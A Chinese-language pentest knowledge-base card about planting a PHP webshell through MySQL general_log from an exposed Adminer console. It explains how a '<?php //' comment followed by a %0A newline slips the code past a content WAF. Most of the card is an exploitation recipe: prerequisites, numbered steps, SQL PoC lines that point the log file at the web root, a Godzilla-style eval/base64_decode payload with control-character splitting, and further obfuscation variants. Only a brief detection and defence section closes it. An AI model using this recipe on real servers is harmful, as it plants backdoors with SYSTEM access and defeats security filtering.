---
id: web-php-rce-general-log-comment-newline-waf-bypass
title: general_log 写马被 WAF 拦截后用 <?php // + %0A 换行拆分代码绕过
type: scenario
domain: web
path: web/php/rce
technique: general-log-php-comment-newline-waf-bypass
tags:
- php
- webshell
- waf-bypass
- general-log
- mysql
- adminer
- comment-newline
- webshell-write
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V984
  verified_at: '2026-11-21T01:02:58+08:00'
  notes: 已对照原文与13张图核对：show variables general_log_file=C:\inetpub\wwwroot\mysql.log、select <?php 放行、phpinfo 被拦 Cancelled、//%0A 绕过与哥斯拉载荷(含%01控制符)及 SYSTEM 权限均与原文一致；%01 的绕过作用原文未说明属未验证点，WAF 类型未确认，均已在卡内限制/原理中注明
url: /docs/web/php/rce/web-php-rce-general-log-comment-newline-waf-bypass/
draft: false
kb_aliases:
- general_log 写马注释换行绕过
- <?php //%0A 绕过 WAF
- Adminer 日志写 shell 被拦绕过
- 单行注释加换行拆分 PHP 代码
- 哥斯拉马 general_log 落地
---

## 一句话结论

当 general_log 写马的 SQL 被 WAF 拦截（直接写 `<?php phpinfo(); ?>` 的请求被取消/重置），而只含 `<?php ` 开标签的语句能正常执行时，可在开标签后接 `//` 单行注释并用 URL 编码换行符 `%0A` 把真正的 PHP 代码放到下一行：PHP 解析时注释在换行处结束、下一行代码照常执行，而 WAF 针对「开标签后紧跟代码/函数调用」的特征匹配失效，从而恢复写马链。

## 原理

- general_log 会把 MySQL 服务端收到的每条 SQL 原文写入 `general_log_file`。把该文件指向 Web 目录下的 `.php` 路径后，日志里的时间戳、连接信息等前缀是普通文本，PHP 从 `<?php` 开标签处开始解析执行，因此 `SELECT '...'` 字符串字面量中携带的 PHP 源码就是最终落盘的 webshell。
- 原文目标存在内容型 WAF：`select '<?php '`（只有开标签，没有可执行代码）能正常返回 Adminer 页面，而 `select '<?php phpinfo(); ?>'` 的请求被中断（返回 Cancelled），说明拦截规则依赖开标签之后出现的代码/函数调用形态，而不是单独命中 `<?php` 字符串。
- 构造 `<?php //` + 换行 + `phpinfo(); ?>`。`//` 是 PHP 单行注释，作用域到行尾；`%0A` 经表单/URL 解码后成为换行符，使注释结束，下一行代码脱离注释正常执行。对 WAF 而言，`<?php` 后紧跟的是注释符而非代码：针对「开标签 + 函数名 + 括号」的相邻 token 正则匹配不到；若 WAF 按行做特征检查，开标签所在行只剩 `<?php //`，payload 位于下一行且不与开标签处于同一匹配段。
- 本质是 WAF 与 PHP 解析器对 `//` 注释和换行的语义理解不一致形成的解析差异：WAF 看到的是「开标签后是注释」，PHP 执行的是「注释在换行处结束后的下一行代码」。
- 哥斯拉等加密 webshell 的整段 PHP 代码也可放在换行之后。原文载荷还在 `eval`、`base64_decode` 与括号之间插入了 `%01` 控制字符；原文环境该载荷成功落盘并连接，`%01` 的具体绕过作用原文未说明，复现时可先原样使用并实测。

## 触发条件

- 已有 SQL 执行入口（本例为暴露的 Adminer 登录页），账号具备 SUPER/SYSTEM_VARIABLES_ADMIN 权限，可执行 `SET GLOBAL general_log` 与 `SET GLOBAL general_log_file`。
- 已知 Web 根目录绝对路径，且 MySQL 进程对 Web 目录有写权限。本例直接 `show variables like '%general%'` 看到默认 `general_log_file` 为 `C:\inetpub\wwwroot\mysql.log`，由此得到站点根目录。
- 存在内容型 WAF，确实拦截直接写马语句，且其规则不覆盖 `//` + 换行形态（需以目标实测为准）。
- 不依赖特定 PHP 版本：`//` 注释与换行在所有 PHP 版本中语义一致；与 PHP 5 专有的 `<script language="php">` 等绕过方式不同。
- 数据库连接账号为 root 或等价高权限（本例凭据来自前置任意文件读取）。

## 利用步骤

1. 用已有数据库凭据登录 SQL 控制台，执行 `show variables like '%general%'`，记录 `general_log` 状态和默认 `general_log_file` 路径，从中推断 Web 根目录。
2. 先发 `select '<?php '` 验证开标签本身不被拦截；再发 `select '<?php phpinfo(); ?>'`，若请求被取消/连接重置，即确认存在针对代码形态的内容过滤。
3. 开启日志并指向 Web 可访问的 `.php` 文件：`set global general_log=on; set global general_log_file='C:\\inetpub\\wwwroot\\shell.php';`
4. 用注释换行形态写入验证马：`select '<?php //%0Aphpinfo(); ?>';`，访问 `shell.php` 确认 `phpinfo` 正常执行。
5. 把同样结构替换为加密 webshell：`select '<?php //%0A$a="<base64 payload>";eval%01(base64_decode%01($a));//"; ?>';`，访问并用哥斯拉等工具连接；原文落地后 `whoami` 为 `nt authority\system`。
6. 清理：关闭 `general_log`、恢复原日志路径，删除验证文件。

## PoC

```sql
-- 被 WAF 拦截（请求取消/重置）
select '<?php phpinfo(); ?>';

-- 绕过：单行注释 + URL 编码换行，%0A 解码为换行后结束注释
select '<?php //%0Aphpinfo(); ?>';
```

原文写哥斯拉马时的语句结构（载荷内容省略）：

```sql
select '<?php //%0A$a="<base64_payload>";eval%01(base64_decode%01($a));//"; ?>';
```

`%0A` 在请求解码后成为换行符；`%01` 为原文载荷中的控制字符分隔符。

## 变体与关联

- 变体：用 `#` 替代 `//` 作单行注释；或用 `%0D%0A` 及其他换行编码结束注释。
- 变体：把敏感函数名拆成多段字符串在下一行拼接（如 `"sys"."tem"`），或用 `chr()`、`base64_decode` 运行时构造函数名，进一步打散 `assert(`、`eval(` 等关键字。
- 变体：代码放在 `?>` 之后并重新用 `<?php` 进入，或利用短标签以外的等价开标签形态，针对只识别 `<?php ` 后直接跟代码的规则。
- 关联：[[web-php-rce-general-log-script-language-tag-concat-waf-bypass]]——同为 general_log 写马被 WAF 拦截后的绕过，但那张卡依赖 PHP 5 的 `<script language="php">` 标签与函数名字符串拼接，本卡依赖 `//` 注释与换行的解析差异，PHP 7+ 同样可用。
- 关联：[[pentest-initial-access-adminer-rogue-mysql-file-read-config-webshell]]——前置的 Adminer 恶意 MySQL 服务端读配置文件获取数据库 root 凭据；[[pentest-initial-access-phpmyadmin-weak-password-general-log-webshell]]、[[web-generic-sqli-mysql-slow-query-log-webshell]]——无 WAF 时的日志写马基础链。
- 限制：WAF 若先做 URL 解码与换行归一化后再跨行匹配、能识别注释符、或直接检测 `general_log_file` 指向 Web 目录的 SQL，则本绕过失效；账号无 SUPER 权限、`secure_file_priv`/目录权限限制日志写入时不成立。

## 检测与防御

- 检测：MySQL 审计日志中的 `SET GLOBAL general_log`、`general_log_file` 变更；Web 目录出现带 SQL 语句/时间戳前缀的新 `.php` 文件。
- 检测：访问日志中对疑似日志马的一次性访问后紧跟加密 POST；请求体同时出现 `general_log`、注释符与换行编码 PHP 代码的组合。
- 检测：请求体中出现 `%01`、`%0c` 等控制字符分隔函数名与括号，或 `//` 后接换行的 `<?php` 片段。
- 防御：数据库账号最小权限，管理入口禁用 root；`general_log_file` 只允许写非 Web 目录，数据库进程对 Web 目录无写权限；移除或限制暴露的 Adminer/phpMyAdmin；WAF 规则先解码归一化再做跨行匹配，并补充注释拆分形态。
